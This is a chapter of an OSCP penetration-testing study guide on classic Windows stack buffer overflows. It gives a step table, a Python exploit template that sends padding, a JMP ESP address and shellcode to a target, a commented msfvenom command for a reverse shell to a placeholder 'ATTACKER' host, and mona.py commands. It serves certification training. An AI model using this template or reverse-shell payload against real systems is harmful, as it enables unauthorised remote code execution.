# 05 — Buffer Overflow — Methodology

[← Back to index](README.md)

## Buffer Overflow on OSCP (Not Included Anymore)

OSCP traditionally included a dedicated Windows 32-bit buffer overflow machine worth 25
points. The newer OSCP+ format has moved away from BOF as a separate machine, but BOF
knowledge is still tested. Master the methodology:

```
fuzz → find offset → control EIP → find bad chars → find JMP ESP → generate shellcode → exploit
```

## 5.1 Buffer Overflow Methodology — Step by Step

| Step | Action | Tool | Output |
|------|--------|------|--------|
| 1. Fuzzing | Send increasingly large buffers until crash | Python script / boofuzz | Approximate buffer size that causes crash |
| 2. Exact Offset | Find exact offset where EIP is overwritten | `msf-pattern_create` | Offset value (e.g. 2003 bytes) |
| 3. Confirm EIP | Overwrite EIP with `B`s (`0x42424242`) | Python script | Confirm control of EIP |
| 4. Bad Characters | Find characters that corrupt the payload | Python script | List of bad chars (e.g. `\x00\x0a`) |
| 5. Find JMP ESP | Find JMP ESP gadget in loaded modules | Immunity + mona | JMP ESP address (e.g. `0x625011AF`) |
| 6. Shellcode | Generate reverse shell shellcode excluding bad chars | msfvenom | Shellcode bytes |
| 7. Exploit | Assemble: padding + EIP(JMP ESP) + NOP sled + shellcode | Python script | Reverse shell received |

## 5.2 Complete BOF Script Template

```python
#!/usr/bin/python3
import socket

TARGET  = '10.11.x.x'
PORT    = 9999
OFFSET  = 2003
RETN    = b'\xAF\x11\x50\x62'    # JMP ESP address (little-endian)
PADDING = b'\x90' * 16           # NOP sled

# msfvenom -p windows/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 \
#   -b '\x00' -f python -v PAYLOAD
PAYLOAD  = b''
PAYLOAD += b'\xXX\xXX...'        # Shellcode goes here

buf  = b'A' * OFFSET
buf += RETN
buf += PADDING
buf += PAYLOAD

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect((TARGET, PORT))
s.recv(1024)
s.send(buf)
s.close()
print('[+] Exploit sent')
```

## 5.3 mona.py Commands (Immunity Debugger)

```text
# Find offset from pattern
!mona findmsp -distance 500

# Find bad characters
!mona bytearray -b '\x00'
!mona compare -f C:\mona\APPNAME\bytearray.bin -a ESP_ADDRESS

# Find JMP ESP in all modules
!mona jmp -r esp -cpb '\x00'

# Find JMP ESP excluding unsafe modules
!mona jmp -r esp -m '*.dll' -cpb '\x00\x0a\x0d'

# Configure mona working folder
!mona config -set workingfolder C:\mona\%p
```

---

[← Prev: 04 — Vulnerability Research](04-vulnerability-research.md) | [Next: 06 — Web Application Attacks →](06-web-application-attacks.md)
